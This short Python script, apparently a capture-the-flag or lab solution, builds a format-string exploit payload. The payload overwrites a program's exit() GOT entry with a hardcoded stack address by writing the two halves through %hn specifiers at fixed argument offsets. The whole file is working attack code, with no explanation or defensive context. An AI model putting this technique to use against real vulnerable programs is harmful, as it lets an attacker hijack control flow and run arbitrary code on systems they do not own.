import sys
from struct import pack

exit_got = 0x080497e0
hack_addr = 0xffffd8d9

low_val  = hack_addr & 0xffff          # 0xd8d9 = 55513
high_val = (hack_addr >> 16) & 0xffff  # 0xffff = 65535

low_target  = exit_got
high_target = exit_got + 2

payload  = "AAAAAAAA"     # 8 bytes padding
payload += pack("<I", low_target)
payload += pack("<I", high_target)
payload += "%" + str(low_val - 16) + "c%10$hn"
payload += "%" + str(high_val - low_val) + "c%11$hn"

sys.stdout.write(payload + "\n")
sys.stdout.flush()